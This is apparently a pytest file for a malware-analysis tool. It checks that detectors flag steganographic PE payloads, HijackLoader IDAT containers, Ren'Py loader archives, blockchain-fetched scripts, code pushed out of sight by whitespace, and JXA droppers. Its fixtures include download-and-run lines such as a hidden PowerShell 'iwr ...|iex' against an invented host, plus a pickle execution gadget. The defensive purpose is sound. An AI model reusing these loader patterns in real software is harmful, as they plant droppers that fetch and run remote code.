"""Loader containers and the code they hide: raw DEFLATE in a picture, HijackLoader's IDAT blocks, Ren'Py games, contracts of a blockchain,
code after hundreds of spaces and compiled JavaScript for Automation. Every name and address is invented, and nothing was tried with real samples."""

from __future__ import annotations

import io
import json
import pickle
import random
import struct
import sys
import time
import zipfile
import zlib
from pathlib import Path

import pytest

sys.path.insert(0, str(Path(__file__).parent))
sys.path.insert(0, str(Path(__file__).parents[1] / "scripts"))
from test_autostart import pkg, rules
from test_invite import _every_rule, _nodes
from test_js_techniques import _analyze, _ms
from test_js_techniques import client  # noqa: F401  (the fixture)

import binkit as bk

from docutracex import idatbox, media, renpy, unlock
from docutracex.parsers import scpt, script_rules

PE = bk.pe(bits=32, gui=False)
CHAIN = "fetch(R,{body:JSON.stringify({method:'eth_call',params:[{to:'0x" + "ab" * 20 + "',data:'0x01020304'},'latest']})}).then(j=>{%s})"


def raw_deflate(b: bytes) -> bytes:
    c = zlib.compressobj(9, zlib.DEFLATED, -15)
    return c.compress(b) + c.flush()


def xor(b: bytes, key: bytes) -> bytes:
    return bytes(c ^ key[i % len(key)] for i, c in enumerate(b))


@pytest.mark.parametrize("body", [
    raw_deflate(PE), xor(raw_deflate(PE), b"\x41"), xor(raw_deflate(PE), b"clave-del-caso"),
    b"abc\xff\x89\xad\x4a" + struct.pack("<I", len(raw_deflate(PE))) + raw_deflate(PE) + b"zz",
    b"\xff\x89\xad\x4a" + struct.pack(">I", len(raw_deflate(PE)) + 8) + b"K3y-Fact" + xor(raw_deflate(PE), b"K3y-Fact")])
def test_raw_deflate(body: bytes) -> None:
    got = media.deflated(body, [("clave", b"clave-del-caso")])
    assert got and got[1] == PE and "raw DEFLATE" in got[0]


def test_raw_deflate_needs_a_program() -> None:
    rnd = random.Random(7)
    assert media.deflated(raw_deflate(b"MZ es un texto cualquiera " * 40), []) is None
    assert not any(media.deflated(rnd.randbytes(3000), []) for _ in range(40))


def test_idat_container() -> None:
    for wrap in (True, False):
        got = idatbox.find(_ms().idat_container(wrap))
        assert len(got) == 1 and got[0]["modules"] == ["ti", "ti64", "modTask"] and got[0]["key"] == "32 a3 49 b3" and PE in got[0]["data"]
    closed = idatbox.find(b"\0" * 9 + idatbox.MAGIC + random.Random(1).randbytes(500))
    assert len(closed) == 1 and closed[0]["data"] == b""                   # said, but not invented
    assert not idatbox.find(_ms()._photo("PNG"))


def test_renpy_reads_without_loading(tmp_path: Path) -> None:
    for loader in (True, False):
        with zipfile.ZipFile(io.BytesIO(_ms().renpy_game_zip(loader))) as z:
            z.extractall(tmp_path / str(loader))
        folder = tmp_path / str(loader) / "Juego" / "data"
        got = list(renpy.scripts(folder / "archive.rpa"))
        assert [n for n, _ in got] == (["script.rpyc"] if loader else [])
    said = renpy.settings((tmp_path / "True/Juego/data/.key").read_bytes())
    assert said == {"file": "recursos.txt", "key": "Factura0187", "runs": "visor.exe"}
    assert renpy.payload(said, (tmp_path / "True/Juego/data/recursos.txt").read_bytes())[:4] == b"PK\x03\x04"

    class Bad:
        def __reduce__(self):
            return (Path.touch, (tmp_path / "ran",))
    evil = zlib.compress(pickle.dumps({"script.rpyc": [(1, 2, Bad())]}))
    p = tmp_path / "x.rpa"
    p.write_bytes(b"RPA-3.0 %016x %08x\n" % (34, 0) + evil)
    assert renpy.is_archive(p.read_bytes()) and list(renpy.scripts(p)) == [] and not (tmp_path / "ran").exists()


def rpa(files: dict[str, bytes]) -> bytes:
    data, index = b"", {}
    for n, b in files.items():
        index[n] = [((34 + len(data)) ^ 7, len(b) ^ 7, b"")]
        data += b
    return b"RPA-3.0 %016x %08x\n" % (34 + len(data), 7) + data + zlib.compress(pickle.dumps(index, 2))


def rpyc(text: str) -> bytes:
    body = zlib.compress(pickle.dumps(({"version": 1}, [text]), 2))
    return b"RENPY RPC2" + struct.pack("<III", 1, 34, len(body)) + struct.pack("<III", 0, 0, 0) + body


def test_an_archive_opens_like_any_other(client) -> None:  # noqa: F811
    data = rpa({"script.rpyc": rpyc("\n    import subprocess\n    subprocess.Popen(['powershell', '-w', 'hidden', '-c', 'iwr https://factura-sync.example.net/a|iex'])\n"),
                "lib/visor.exe": PE, "gui/logo.png": b"\x89PNG" + b"\0" * 40, "gui/other.png": PE + b"x"})
    for name in ("archive.rpa", "datos"):                                  # by its extension, and by its content
        _, res = _analyze(client, name, data)
        names = {n["filename"] for n in _nodes(res)}
        assert {"script.rpyc", "visor.exe", "other.png", "script.renpy.py"} <= names and "logo.png" not in names, names
        assert _every_rule(res)["renpy:loader"] == "high"


def test_the_updater_of_the_engine_is_not_a_loader(tmp_path: Path) -> None:
    own = ("import subprocess, requests\nclass UpdateCancelled(Exception):\n    pass\nclass Updater(threading.Thread):\n    def run(self):\n"
           "        requests.get(self.url, proxies=renpy.exports.proxies)\n        subprocess.Popen(cmd)\n")
    p = tmp_path / "a.rpa"
    for name, text, want in (("renpy/common/00updater.rpyc", own, 0), ("script.rpyc", own, 1), ("renpy/common/00updater.rpyc", own + "import os\nos.system('powershell -enc a')\n", 1),
                             ("renpy/common/00updater.rpyc", own + "exec(base64.b64decode(x))\n", 1)):
        p.write_bytes(rpa({name: rpyc(text)}))
        assert len(list(renpy.scripts(p))) == want, (name, text[-40:])


def test_the_code_keeps_no_margin() -> None:
    assert renpy.code(rpyc("\n    import os\n    if os:\n        x = 1\n")) == "import os\nif os:\n    x = 1\n"


def test_a_damaged_archive(tmp_path: Path) -> None:
    for n, b in enumerate((b"RPA-3.0 ", b"RPA-3.0 00000000ffffffff 00000000\n", b"RPA-3.0 %016x 00000000\n" % 34 + zlib.compress(b"\0" * 50_000_000),
                           b"RPA-3.0 %016x 00000000\n" % 34 + zlib.compress(pickle.dumps({"a": [(1 << 40, 5)]}, 2)))):
        p = tmp_path / f"{n}.rpa"
        p.write_bytes(b)
        got = unlock.extract_archive(p, tmp_path / "out", [])
        assert not [e for e in got["entries"] if e.get("file")]


def test_deflate_in_base64_between_marks() -> None:
    how, data, kind = media.find(_ms().photo_marked_deflate_png(), [])
    assert kind == "exe" and data[:2] == b"MZ" and "XOR 0x5a, then raw DEFLATE" in how


def test_renpy_settings_in_json() -> None:
    import base64
    raw = base64.b64encode(json.dumps({"filename": "a.txt", "password": "x1", "exec_file": "v.exe"}).encode())
    assert renpy.settings(raw) == {"file": "a.txt", "key": "x1", "runs": "v.exe"}
    assert all(renpy.settings(b) is None for b in (b"[core]\nx = 1\n", b"{}" * 10, b"\0" * 64, b'{"filename": 1, "password": "b"}'))


@pytest.mark.parametrize(("then", "want"), [("s.src=d(j)+'/a'", True), ("eval(d(j))", True), ("document.title=d(j)", False), ("list.forEach(function (x) { show(x) })", False), ("new Function(d(j))()", True)])
def test_a_contract_that_says_what_to_run(then: str, want: bool) -> None:
    assert ("js_chain_payload" in {h["rule"] for h in script_rules.scan(CHAIN % then, "js")}) is want


def test_libraries_of_a_blockchain_are_not_it() -> None:
    code = "class P{call(t){return this.send('eth_call',[{to:t.to,data:t.data},'latest'])}}\nel.innerHTML='saldo';"
    assert "js_chain_payload" not in {h["rule"] for h in script_rules.scan(code, "js")}


@pytest.mark.parametrize(("code", "want"), [
    ("const p = new ethers.providers.JsonRpcProvider('https://nodo.example'); const c = new ethers.Contract(A, abi, p); eval(atob(await c.get()))", True),
    ("const w = new Web3(`https://nodo.example`); w.eth.call(q).then(d => { window.location.href = read(d) })", True),
    ("fetch('https://api.trongrid.io/v1/accounts/TXYZopYRdj2D9XRtbG411XZZ3kM5VkAeBf/transactions').then(r => r.text()).then(t => { new Function(t)() })", True),
    ("const p = new ethers.JsonRpcProvider('https://nodo.example'); show(await p.getBalance(me)); window.location.href = '/facturas'", False),
    ("const w = new Web3('http://127.0.0.1:7545'); eval('1')", False),
    ("const w = new Web3('https://nodo.example'); w.eth.getBalance(me).then(function (x) { show(x) })", False),
    ("const w = new Web3('https://nodo.example'); var g = Function('return this')(); const location = path.join(a, b)", False)])
def test_a_blockchain_read_with_a_library(code: str, want: bool) -> None:
    assert ("js_chain_library" in {h["rule"] for h in script_rules.scan(code, "js")}) is want


FAR = " " * 400


@pytest.mark.parametrize(("name", "text", "want"), [
    ("main.go", 'func main() {' + FAR + ';exec.Command("curl", "https://factura-sync.example.net/x").Run()\n}', True),
    ("a/A.csproj", "<PreBuildEvent>echo" + FAR + "&amp; powershell -w hidden -c iwr https://factura-sync.example.net/x</PreBuildEvent>", True),
    ("b.cs", "class A{}" + FAR + "class B{ static void M(){ System.Diagnostics.Process.Start(\"visor.exe\"); } }", True),
    ("main.go", "var t = []int{1," + FAR + "2, 3, 4, 5, 6, 7, 8, 9, 10, 11, 12, 13, 14, 15, 16, 17}", False),
    ("t.h", "#define A 1" + FAR + "/* the width of the table of results, in characters */", False)])
def test_code_out_of_sight(tmp_path: Path, name: str, text: str, want: bool) -> None:
    res = pkg(tmp_path, {"v/.gitignore": "", f"v/{name}": text})
    assert res and ("repo_code_out_of_sight" in rules(res, "high")) is want, res["findings"]


def test_jxa() -> None:
    def has(code: str) -> bool:
        return "js_jxa_dropper" in {h["rule"] for h in script_rules.scan(code, "js")}
    assert has("ObjC.import('Foundation');var d=$.NSData.dataWithContentsOfURL(u);d.writeToFileAtomically('/tmp/a',true);$.system('/tmp/a')")
    assert not has("ObjC.import('Foundation');var d=$.NSData.dataWithContentsOfURL(u);d.length")
    assert not has("$.ajax({url:'/a'});window.openURL('b')")
    text = scpt.jxa_source(_ms().jxa_compiled_scpt())
    assert has(text) and scpt.pushed_away(text) and not scpt.pushed_away("a\n\n\nb\n" * 50)
    assert has(scpt.jxa_source(_ms().jxa_compiled_scpt()[:-30] + b"\xff" * 99)) and scpt.jxa_source(b"FasdUAS 1.101.10") == ""


def test_hostile_files_end_soon(tmp_path: Path) -> None:
    t = time.monotonic()
    idatbox.find(idatbox.MAGIC * 200_000)
    idatbox.find((b"\0\0\0\x08" + idatbox.MAGIC + b"\0" * 8) * 100_000)
    scpt.pushed_away("\n" * 500_000)
    scpt.pushed_away("x" * 2_000_000)
    scpt.jxa_source(b"JsOsaDAS1.001.00bplist00" + b"\xff" * 1_000_000)
    renpy.loads("import " * 200_000)
    script_rules.scan("'eth_call';" * 50_000, "js")
    script_rules.scan("new Web3('https://a';\n" * 50_000, "js")
    p = tmp_path / "a.rpa"
    p.write_bytes(b"RPA-3.0 %016x %08x\n" % (34, 0) + zlib.compress(b"\x80\x02}" + b"(" * 5_000_000))
    assert list(renpy.scripts(p)) == []
    assert time.monotonic() - t < 30


@pytest.mark.parametrize(("sample", "name", "want", "child", "address"), [
    ("photo_deflate_png", "foto.png", {"stego:payload"}, ".exe", ""),
    ("idat_container", "portada.png", {"stego:hijackloader"}, ".module1.exe", ""),
    ("renpy_game_zip", "juego.zip", {"renpy:loader", "renpy:payload"}, "visor.exe", "https://factura-sync.example.net/juego"),
    ("chain_page_html", "factura.html", {"js_chain_payload"}, "", "https://nodo.factura-sync.example.net/"),
    ("photo_marked_deflate_png", "foto.png", {"stego:payload"}, ".exe", ""),
    ("chain_library_html", "factura.html", {"js_chain_library"}, "", ""),
    ("repo_far_code_zip", "visor.zip", {"repo_code_out_of_sight"}, "", "https://factura-sync.example.net/visor.txt"),
    ("jxa_compiled_scpt", "instalador.scpt", {"scpt:jxa", "js_jxa_dropper"}, ".source.js", "https://factura-sync.example.net/visor.bin")])
def test_the_samples(client, sample: str, name: str, want: set, child: str, address: str) -> None:  # noqa: F811
    _, res = _analyze(client, name, getattr(_ms(), sample)())
    got = _every_rule(res)
    assert want <= set(got), got
    assert all(got[r] == "high" for r in want - {"scpt:jxa"}), got
    assert not child or any(n["filename"].endswith(child) for n in _nodes(res)), [n["filename"] for n in _nodes(res)]
    found = {i["value"] for i in json.loads((res / "iocs.json").read_text("utf-8"))["iocs"]}
    assert not address or address in found, found
